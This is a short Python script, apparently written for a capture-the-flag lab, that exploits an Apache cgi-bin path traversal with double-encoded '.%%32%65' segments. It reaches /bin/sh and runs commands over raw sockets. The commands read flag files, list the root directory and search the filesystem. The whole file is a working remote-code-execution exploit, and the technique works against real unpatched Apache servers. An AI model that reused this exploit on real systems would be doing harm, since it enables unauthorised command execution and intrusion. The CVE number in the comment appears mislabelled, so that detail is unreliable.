import socket
import time

HOST = "127.0.0.1"
PORT = 32796

# Confirmed CVE-2021-42019 traversal: .%%32%65 raw bytes -> first decode %2e -> second decode .
# 4 levels of .. reaches filesystem root from /usr/local/apache2/cgi-bin/
TRAVERSE = b"/cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/bin/sh"

def run_cmd(body_bytes, label=""):
    s = socket.socket()
    s.settimeout(15)
    try:
        s.connect((HOST, PORT))
        req = (b"POST " + TRAVERSE + b" HTTP/1.1\r\n"
               b"Host: 127.0.0.1:32796\r\n"
               b"Content-Type: application/x-www-form-urlencoded\r\n"
               b"Content-Length: " + str(len(body_bytes)).encode() + b"\r\n"
               b"\r\n" + body_bytes)
        s.send(req)
        time.sleep(1)
        resp = b""
        while True:
            chunk = s.recv(4096)
            if not chunk:
                break
            resp += chunk
        status_line = resp.split(b"\r\n")[0].decode(errors="replace")
        idx = resp.find(b"\r\n\r\n")
        body = resp[idx+4:] if idx != -1 else b""
        print(f"=== [{label}] Status: {status_line}")
        print(f"=== [{label}] Body:")
        print(body.decode(errors="replace"))
        print()
    except Exception as e:
        print(f"[{label}] Error: {e}")
        print()
    finally:
        s.close()

# Payload 1: directly cat the discovered FLAG.txt and enumerate root
cmd1 = b"echo;cat /FLAG.txt;echo '---LS---';ls -la /;echo '---FIND---';find / -maxdepth 1 -iname '*flag*'"
run_cmd(cmd1, "cat FLAG.txt + enumerate root")

# Payload 2: broader flag search depth 2
cmd2 = b"echo;find / -maxdepth 2 -iname '*flag*' 2>/dev/null;echo '---CAT flag---';cat /flag 2>&1;echo '---CAT flag.txt---';cat /flag.txt 2>&1"
run_cmd(cmd2, "deep find + fallback flag paths")

print("[*] done")